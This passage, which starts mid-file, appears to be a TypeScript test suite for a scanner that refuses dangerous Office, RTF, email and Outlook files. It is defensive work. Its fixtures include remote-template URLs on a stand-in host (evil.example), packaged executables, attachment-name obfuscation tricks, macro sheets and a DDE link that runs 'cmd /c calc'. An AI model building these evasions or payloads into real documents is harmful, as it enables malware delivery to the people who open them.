    const wide = String.fromCharCode(0xff, 0xfe) + [...`<Relationships>${template('https://evil.example/t.dotm')}</Relationships>`].map((c) => `${c}\0`).join('')
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/settings.xml.rels': wide }), 'a.docx')).toBe(REFUSED.template)
    const prefixed = '<r:Relationship Id="rId1" Type="http://x/attachedTemplate" Target="https://evil.example/t.dotm"/>'
    expect(await inspectFile(await zip(rels(prefixed)), 'a.docx')).toBe(REFUSED.template)
  })

  it('reads every relationship file and all of a long one', async () => {
    const many: Record<string, string> = { ...DOCX }
    for (let i = 0; i < 250; i++) many[`ppt/slides/_rels/slide${i}.xml.rels`] = '<Relationships/>'
    many['word/_rels/settings.xml.rels'] = `<Relationships>${template('https://evil.example/t.dotm')}</Relationships>`
    expect(await inspectFile(await zip(many), 'a.docx')).toBe(REFUSED.template)
    // The same number of ordinary ones is an ordinary long document.
    delete many['word/_rels/settings.xml.rels']
    expect(await inspectFile(await zip(many), 'a.docx')).toBeNull()
    const padded = `<Relationships>${' '.repeat(1_200_000)}${template('https://evil.example/t.dotm')}</Relationships>`
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/settings.xml.rels': padded }), 'a.docx')).toBe(REFUSED.template)
  })

  it('reads an embedded object whatever it is called', async () => {
    const wrapped = `\x01Ole10Native....invoice.exe\0C:\\Temp\\invoice.exe\0`
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/object1.dat': wrapped }), 'a.docx')).toBe(REFUSED.program)
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/Microsoft_Excel_Sheet1.xlsx': 'PK....a spreadsheet' }), 'a.docx')).toBeNull()
  })

  it('refuses rich text that fetches its template from elsewhere', async () => {
    expect(await inspectFile(text('{\\rtf1{\\*\\template http://evil.example/t.dotm}Hello}'), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(text('{\\rtf1{\\*\\template \\\\\\\\server\\\\share\\\\t.dotm}Hello}'), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(text("{\\rtf1{\\*\\template \\'68ttp://evil.example/t.dotm}Hello}"), 'a.rtf')).toBe(REFUSED.template)
    // The author's own template, as Word writes it.
    expect(await inspectFile(text('{\\rtf1{\\*\\template C:\\\\Users\\\\me\\\\Templates\\\\Letter.dotx}Hello}'), 'a.rtf')).toBeNull()
    expect(await inspectFile(text('{\\rtf1{\\*\\template Normal.dotm}Hello}'), 'a.rtf')).toBeNull()
  })

  it('refuses an email whose program attachment has its name split or encoded', async () => {
    const eml = (attachment: string) => text(`Received: from mail\r\nSubject: Scope\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Disposition: attachment; ${attachment}\r\n\r\nAAAA\r\n--b--`)
    expect(await inspectFile(eml('filename*0="run.e"; filename*1="xe"'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml("filename*0*=utf-8''run%2E; filename*1*=exe"), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml('filename="=?utf-8?B?cnVuLmV4ZQ==?="'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml('filename="=?utf-8?Q?run=2Eexe?="'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml('filename="run.exe."'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml('\r\n filename="run.exe"'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml('filename="=?utf-8?B?U2NvcGUucGRm?="'), 'a.eml')).toBeNull()
  })

  it('takes an email whose own text only looks like an attachment name', async () => {
    expect(await inspectFile(text('From: a@example.com\r\nSubject: Hosting\r\n\r\nThe host name = example.com\r\nSee https://example.com/?name=acme.com\r\n'), 'a.eml')).toBeNull()
  })

  it('refuses an Office document saved as XML that carries macros', async () => {
    const flat = (part: string) => text(`<?xml version="1.0"?><?mso-application progid="Word.Document"?><pkg:package>${part}</pkg:package>`)
    expect(await inspectFile(flat('<pkg:part pkg:name="/word/vbaProject.bin"/>'), 'a.xml')).toBe(REFUSED.macros)
    expect(await inspectFile(flat('<pkg:part pkg:name="/word/x.bin" pkg:contentType="application/vnd.ms-office.vbaProj&#101;ct"/>'), 'a.xml')).toBe(REFUSED.macros)
    expect(await inspectFile(text('<?mso-application progid="Word.Document"?><w:wordDocument w:macrosPresent="yes"/>'), 'a.xml')).toBe(REFUSED.macros)
    // The same kinds of file without macros, and plain data, are ordinary.
    expect(await inspectFile(text('<?mso-application progid="Word.Document"?><w:wordDocument w:macrosPresent="no"/>'), 'a.xml')).toBeNull()
    expect(await inspectFile(text('<?mso-application progid="Excel.Sheet"?><Workbook/>'), 'a.xml')).toBeNull()
    expect(await inspectFile(text('<notes>We removed the vbaProject last year.</notes>'), 'a.xml')).toBeNull()
  })
})

describe('the older Office files, read as the small file systems they are', () => {
  const record = (kind: number, data: Uint8Array) => join(le(kind, 2), le(data.length, 2), data)
  /** A workbook's stream: its start, one sheet of the kind given, its end. */
  const workbook = (sheetKind: number, ...more: Uint8Array[]) =>
    join(record(0x0809, join(le(0x0600, 2), le(0x0005, 2))), ...more, record(0x0085, join(le(0, 4), Uint8Array.from([0, sheetKind]), text('\x05Sheet'))), record(0x000a, new Uint8Array(0)))
  const packaged = (name: string) => `\x02\0\0\0\x02\0${name}\0C:\\Temp\\${name}\0`

  it('takes ordinary ones, with small streams and large', async () => {
    expect(await inspectFile(cfb({ Workbook: workbook(0), '\x05SummaryInformation': 'Title: setup.exe\0' }), 'a.xls')).toBeNull()
    expect(await inspectFile(cfb({ WordDocument: new Uint8Array(9000), '1Table': new Uint8Array(5000), 'ObjectPool/_1/\x01CompObj': 'Paint' }), 'a.doc')).toBeNull()
    expect(await inspectFile(cfb({ 'PowerPoint Document': new Uint8Array(0), 'Current User': 'x' }), 'a.ppt')).toBeNull()
  })

  it('refuses one that is the container in name only', async () => {
    expect(await inspectFile(join(OLE_HEADER, text('plain old document')), 'a.doc')).toBe(REFUSED.unreadable)
  })

  it('refuses a macro project by the storage it is kept in', async () => {
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64), 'Macros/PROJECT': 'x' }), 'a.doc')).toBe(REFUSED.macros)
    expect(await inspectFile(cfb({ Workbook: workbook(0), '_VBA_PROJECT_CUR/PROJECT': 'x' }), 'a.xls')).toBe(REFUSED.macros)
    // A workbook with macros embedded in a document is still a workbook with macros.
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/_VBA_PROJECT_CUR/VBA/dir': 'x' }), 'a.doc')).toBe(REFUSED.macros)
  })

  it('refuses a workbook with one of Excel 4.0\'s macro sheets, or a macro module', async () => {
    expect(await inspectFile(cfb({ Workbook: workbook(1) }), 'a.xls')).toBe(REFUSED.macros)
    expect(await inspectFile(cfb({ Workbook: workbook(6) }), 'a.xls')).toBe(REFUSED.macros)
    expect(await inspectFile(cfb({ Book: workbook(1) }), 'a.xls')).toBe(REFUSED.macros)
    // The list of sheets calls it a worksheet, but the sheet itself says what it is.
    expect(await inspectFile(cfb({ Workbook: join(workbook(0), record(0x0809, join(le(0x0600, 2), le(0x0040, 2)))) }), 'a.xls')).toBe(REFUSED.macros)
    // A large workbook is read through its chain of sectors.
    expect(await inspectFile(cfb({ Workbook: join(record(0x00fc, new Uint8Array(6000)), workbook(1)) }), 'a.xls')).toBe(REFUSED.macros)
    expect(await inspectFile(cfb({ Workbook: join(record(0x00fc, new Uint8Array(6000)), workbook(0)) }), 'a.xls')).toBeNull()
  })

  it('refuses a password-protected workbook or document, which cannot be checked', async () => {
    expect(await inspectFile(cfb({ Workbook: workbook(0, record(0x002f, new Uint8Array(6))) }), 'a.xls')).toBe(REFUSED.locked)
    const fib = new Uint8Array(64)
    fib[11] = 0x01
    expect(await inspectFile(cfb({ WordDocument: fib }), 'a.doc')).toBe(REFUSED.locked)
    expect(await inspectFile(cfb({ Workbook: workbook(0, record(0x002f, new Uint8Array(6))) }), 'a.xls', ['locked'])).toBeNull()
  })

  it('refuses a program packaged inside a document or a workbook, and takes a packaged document', async () => {
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1234/\x01Ole10Native': packaged('invoice.exe') }), 'a.doc')).toBe(REFUSED.program)
    expect(await inspectFile(cfb({ Workbook: workbook(0), 'MBD0001/\x01Ole10Native': packaged('run.vbs') }), 'a.xls')).toBe(REFUSED.program)
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1234/\x01Ole10Native': packaged('terms.pdf') }), 'a.doc')).toBeNull()
    // A large one, kept in sectors of its own.
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/\x01Ole10Native': 'x'.repeat(5000) + packaged('invoice.exe') }), 'a.doc')).toBe(REFUSED.program)
  })

  it('opens the objects a presentation carries and refuses a program among them', async () => {
    const object = async (inner: Uint8Array) => {
      const packed = new Uint8Array(await new Response(new Blob([inner as BlobPart]).stream().pipeThrough(new CompressionStream('deflate'))).arrayBuffer())
      return join(le(0x0010, 2), le(0x1011, 2), le(packed.length + 4, 4), le(inner.length, 4), packed)
    }
    const slide = join(le(0x000f, 2), le(0x03e8, 2), le(8, 4), le(0, 2), le(0x03e9, 2), le(0, 4))
    const bad = cfb({ 'PowerPoint Document': join(slide, await object(cfb({ '\x01Ole10Native': packaged('invoice.exe') }))) })
    expect(await inspectFile(bad, 'a.ppt')).toBe(REFUSED.program)
    const macro = cfb({ 'PowerPoint Document': join(slide, await object(cfb({ Workbook: workbook(1) }))) })
    expect(await inspectFile(macro, 'a.ppt')).toBe(REFUSED.macros)
    const fine = cfb({ 'PowerPoint Document': join(slide, await object(cfb({ Workbook: workbook(0) }))) })
    expect(await inspectFile(fine, 'a.ppt')).toBeNull()
    // One that says it is packed and will not unpack can't be checked.
    const broken = cfb({ 'PowerPoint Document': join(le(0x0010, 2), le(0x1011, 2), le(12, 4), le(99, 4), text('not zlib')) })
    expect(await inspectFile(broken, 'a.ppt')).toBe(REFUSED.unreadable)
  })

  it('reads an Outlook attachment\'s name from its own stream, long or short', async () => {
    const attachment = (stream: string, name: Uint8Array) => cfb({ [`__attach_version1.0_#00000000/__substg1.0_${stream}`]: name })
    // Longer than one 64-byte piece, so its bytes are not side by side in the file.
    expect(await inspectFile(attachment('3707001F', utf16('Quarterly figures for the board and the auditors.exe')), 'a.msg')).toBe(REFUSED.program)
    expect(await inspectFile(attachment('3704001E', text('UPDATE~1.EXE')), 'a.msg')).toBe(REFUSED.program)
    expect(await inspectFile(attachment('3707001F', utf16('Quarterly figures for the board and the auditors.pdf')), 'a.msg')).toBeNull()
    // A recipient or a subject that ends like a program's name is not an attachment.
    expect(await inspectFile(cfb({ '__recip_version1.0_#00000000/__substg1.0_3001001F': utf16('sales@example.com'), '__substg1.0_0037001F': utf16('About run.exe') }), 'a.msg')).toBeNull()
  })

  it('opens a message attached to an Outlook message', async () => {
    const holding = (inner: Uint8Array, name = 'Forwarded.msg') => cfb({
      '__attach_version1.0_#00000000/__substg1.0_3707001F': utf16(name),
      '__attach_version1.0_#00000000/__substg1.0_37010102': inner,
    })
    const bad = cfb({ '__attach_version1.0_#00000000/__substg1.0_3707001F': utf16('update.exe') })
    const good = cfb({ '__attach_version1.0_#00000000/__substg1.0_3707001F': utf16('Scope.pdf') })
    expect(await inspectFile(holding(bad), 'a.msg')).toBe(REFUSED.program)
    expect(await inspectFile(holding(good), 'a.msg')).toBeNull()
    const eml = text('From: a@example.com\r\nSubject: x\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Disposition: attachment; filename="run.exe"\r\n\r\nAAAA\r\n--b--')
    expect(await inspectFile(holding(eml, 'Forwarded.eml'), 'a.msg')).toBe(REFUSED.program)
    // Messages inside messages are opened so far and no further.
    expect(await inspectFile(holding(holding(holding(good))), 'a.msg')).toBeNull()
    expect(await inspectFile(holding(holding(holding(holding(good)))), 'a.msg')).toBe(REFUSED.unreadable)
    // One embedded as an object has its attachments in the same file.
    const embedded = cfb({
      '__attach_version1.0_#00000000/__substg1.0_3701000D/__attach_version1.0_#00000000/__substg1.0_3707001F': utf16('update.exe'),
    })
    expect(await inspectFile(embedded, 'a.msg')).toBe(REFUSED.program)
  })
})

describe('an email attached to an email', () => {
  const b64 = (bytes: Uint8Array) => (btoa(String.fromCharCode(...bytes)).match(/.{1,76}/g) ?? []).join('\r\n')
  const inner = (attachment: string) => text(`From: a@example.com\r\nSubject: Inner\r\nContent-Type: multipart/mixed; boundary=in\r\n\r\n--in\r\nContent-Disposition: attachment; filename="${attachment}"\r\n\r\nAAAA\r\n--in--\r\n`)
  const outer = (headers: string, body: string, boundary = 'out') =>
    text(`From: b@example.com\r\nSubject: Fwd\r\nContent-Type: multipart/mixed; boundary=${boundary}\r\n\r\n--${boundary}\r\nContent-Type: text/plain\r\n\r\nSee attached.\r\n--${boundary}\r\n${headers}\r\n\r\n${body}\r\n--${boundary}--\r\n`)

  it('reads one attached as it is', async () => {
    const plain = outer('Content-Type: message/rfc822', new TextDecoder('latin1').decode(inner('run.exe')))
    expect(await inspectFile(plain, 'a.eml')).toBe(REFUSED.program)
  })

  it('unpacks one attached in base64 or quoted-printable', async () => {
    const packed = (name: string) => outer('Content-Type: message/rfc822\r\nContent-Transfer-Encoding: base64', b64(inner(name)))
    expect(await inspectFile(packed('run.exe'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(packed('Scope.pdf'), 'a.eml')).toBeNull()
    const named = outer('Content-Type: application/octet-stream; name="Forwarded.eml"\r\nContent-Transfer-Encoding: base64', b64(inner('run.exe')))
    expect(await inspectFile(named, 'a.eml')).toBe(REFUSED.program)
    const quoted = outer('Content-Type: message/rfc822\r\nContent-Transfer-Encoding: quoted-printable', new TextDecoder('latin1').decode(inner('run.exe')).replace(/=/g, '=3D').replace(/\./g, '=2E'))
    expect(await inspectFile(quoted, 'a.eml')).toBe(REFUSED.program)
  })

  it('opens an Outlook message attached to an email', async () => {
    const msg = (name: string) => cfb({ '__attach_version1.0_#00000000/__substg1.0_3707001F': utf16(name) })
    const attached = (name: string) => outer('Content-Type: application/vnd.ms-outlook; name="Forwarded.msg"\r\nContent-Transfer-Encoding: base64', b64(msg(name)))
    expect(await inspectFile(attached('update.exe'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(attached('Scope.pdf'), 'a.eml')).toBeNull()
  })

  it('opens them so deep and no deeper', async () => {
    const wrap = (message: Uint8Array, n: number) => outer('Content-Type: message/rfc822\r\nContent-Transfer-Encoding: base64', b64(message), `level${n}`)
    let message = inner('Scope.pdf')
    for (let n = 0; n < 3; n++) message = wrap(message, n)
    expect(await inspectFile(message, 'a.eml')).toBeNull()
    expect(await inspectFile(wrap(message, 3), 'a.eml')).toBe(REFUSED.unreadable)
    // A program three messages down is still found.
    let hidden = inner('run.exe')
    for (let n = 0; n < 3; n++) hidden = wrap(hidden, n)
    expect(await inspectFile(hidden, 'a.eml')).toBe(REFUSED.program)
  })

  it('takes ordinary attachments in base64, which are not messages', async () => {
    const pdf64 = outer('Content-Type: application/pdf; name="Scope.pdf"\r\nContent-Transfer-Encoding: base64\r\nContent-Disposition: attachment; filename="Scope.pdf"', b64(text('%PDF-1.7 not a message')))
    expect(await inspectFile(pdf64, 'a.eml')).toBeNull()
  })
})

describe('Excel 4.0 macro sheets in the newer workbooks', () => {
  const XLSX = { '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>' }
  it('refuses one by its folder, by what the file says its parts are, or by how the workbook points at it', async () => {
    expect(await inspectFile(await zip({ ...XLSX, 'xl/macrosheets/sheet1.xml': '<xm:macrosheet/>' }), 'a.xlsx')).toBe(REFUSED.macros)
    const types = '<Types><Override PartName="/xl/sheets/x.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>'
    expect(await inspectFile(await zip({ ...XLSX, '[Content_Types].xml': types }), 'a.xlsx')).toBe(REFUSED.macros)
    expect(await inspectFile(await zip({ ...XLSX, '[Content_Types].xml': types.replace('macrosheet', 'macroshe&#101;t') }, true), 'a.xlsx')).toBe(REFUSED.macros)
    const rels = '<Relationships><Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="sheets/x.xml"/></Relationships>'
    expect(await inspectFile(await zip({ ...XLSX, 'xl/_rels/workbook.xml.rels': rels }), 'a.xlsx')).toBe(REFUSED.macros)
  })

  it('refuses a macro project whatever its part is called', async () => {
    const types = '<Types><Override PartName="/xl/data.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>'
    expect(await inspectFile(await zip({ ...XLSX, '[Content_Types].xml': types, 'xl/data.bin': 'x' }), 'a.xlsx')).toBe(REFUSED.macros)
  })

  it('takes an ordinary workbook', async () => {
    const types = '<Types><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>'
    expect(await inspectFile(await zip({ ...XLSX, '[Content_Types].xml': types, 'xl/worksheets/sheet1.xml': '<worksheet/>' }), 'a.xlsx')).toBeNull()
  })
})

describe('relationship tags, found by hand', () => {
  it('reads each tag, prefixed or not, and passes over the list around them', () => {
    expect(relationshipTags('<Relationships><Relationship Id="a" Target="x"/><r:Relationship Id="b"/></Relationships>'))
      .toEqual(['<Relationship Id="a" Target="x"/>', '<r:Relationship Id="b"/>'])
    expect(relationshipTags('<Relationships/>')).toEqual([])
  })

  it('gives up at once on a tag that never closes or runs on too long', () => {
    const started = Date.now()
    expect(relationshipTags('<Relationship '.repeat(300_000))).toBeNull()
    expect(Date.now() - started).toBeLessThan(1000)
    expect(relationshipTags(`<Relationship Target="${'a'.repeat(10_000)}">`)).toBeNull()
  })

  it('refuses a document whose relationships never close as unreadable', async () => {
    const started = Date.now()
    const found = await inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': '<Relationship '.repeat(300_000) }, true), 'a.docx')
    expect(found).toBe(REFUSED.unreadable)
    expect(Date.now() - started).toBeLessThan(5000)
  })
})

describe('more kinds of program', () => {
  const eml = (name: string) => text(`Received: from mail\r\nSubject: Scope\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Disposition: attachment; filename="${name}"\r\n\r\nAAAA\r\n--b--`)
  const wrapped = (name: string) => `\x01Ole10Native....${name}\0C:\\Temp\\${name}\0`

  it('refuses the ones Windows runs on a double-click that the list once missed', async () => {
    for (const name of ['setup.pif', 'tool.cpl', 'fix.reg', 'console.msc', 'guide.chm', 'x.settingcontent-ms', 'go.application']) {
      expect(await inspectFile(eml(name), 'a.eml')).toBe(REFUSED.program)
      expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': wrapped(name) }), 'a.docx')).toBe(REFUSED.program)
    }
  })

  it('sees a packaged program through the full stops and spaces Windows drops', async () => {
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': '\x01Ole10Native....evil.exe.\0' }), 'a.docx')).toBe(REFUSED.program)
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': '\x01Ole10Native....evil.exe . \0' }), 'a.docx')).toBe(REFUSED.program)
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': wrapped('terms.pdf') }), 'a.docx')).toBeNull()
  })
})

describe('an older workbook\'s links to other programs', () => {
  const record = (kind: number, data: Uint8Array) => join(le(kind, 2), le(data.length, 2), data)
  const book = (...more: Uint8Array[]) => join(record(0x0809, join(le(0x0600, 2), le(0x0005, 2))), ...more, record(0x000a, new Uint8Array(0)))
  /** A link to another workbook or a DDE server: how many sheets it names, then its path's length, a flag for two-byte text, the path and the sheets. */
  const supbook = (path: string, sheets: string[], wide = false) =>
    record(0x01ae, join(le(sheets.length, 2), le(path.length, 2), Uint8Array.of(wide ? 1 : 0), wide ? utf16(path) : text(path),
      ...sheets.map((sheet) => join(le(sheet.length, 2), Uint8Array.of(0), text(sheet)))))

  it('refuses a DDE link, which starts another program for its data', async () => {
    expect(await inspectFile(cfb({ Workbook: book(supbook('cmd\x03/c calc', [])) }), 'a.xls')).toBe(REFUSED.template)
    expect(await inspectFile(cfb({ Workbook: book(supbook('cmd\x03/c calc', [], true)) }), 'a.xls')).toBe(REFUSED.template)
    expect(await inspectFile(cfb({ Workbook: book(supbook('cmd\x03/c calc', [])) }), 'a.xls', ['templates'])).toBeNull()
  })

  it('takes the workbook itself, an add-in\'s functions and a link to another workbook', async () => {
    const self = record(0x01ae, join(le(1, 2), le(0x0401, 2)))
    const addIn = record(0x01ae, join(le(1, 2), le(0x3a01, 2)))
    expect(await inspectFile(cfb({ Workbook: book(self, addIn, supbook('\x01C\x03Docs\x03Budget.xls', ['Sheet1'])) }), 'a.xls')).toBeNull()
  })

  /** A name a link brings in: its flags, then (unread here) where it points and its name. */
  const externName = (flags: number, name = 'calc') => record(0x0023, join(le(flags, 2), le(0, 4), Uint8Array.of(name.length, 0), text(name)))

  it('refuses a name brought in as a DDE item or an OLE object, under a link with sheets or none at all', async () => {
    const budget = supbook('\x01C\x03Docs\x03Budget.xls', ['Sheet1'])
    // Kept up to date (fWantAdvise), as a picture (fWantPict), an OLE object (fOle) and an OLE link (fOleLink).
    for (const flags of [0x0002, 0x0004, 0x0008, 0x0010]) {
      expect(await inspectFile(cfb({ Workbook: book(budget, externName(flags)) }), 'a.xls')).toBe(REFUSED.template)
    }
    // An older workbook has no link records, only the names.
    expect(await inspectFile(cfb({ Workbook: book(externName(0x0002)) }), 'a.xls')).toBe(REFUSED.template)
  })

  it('takes a name from another workbook, and an add-in\'s function', async () => {
    const budget = supbook('\x01C\x03Docs\x03Budget.xls', ['Sheet1'])
    const addIn = record(0x01ae, join(le(1, 2), le(0x3a01, 2)))
    expect(await inspectFile(cfb({ Workbook: book(budget, externName(0, 'Rate'), addIn, externName(0, 'EUROCONVERT')) }), 'a.xls')).toBeNull()
  })
})
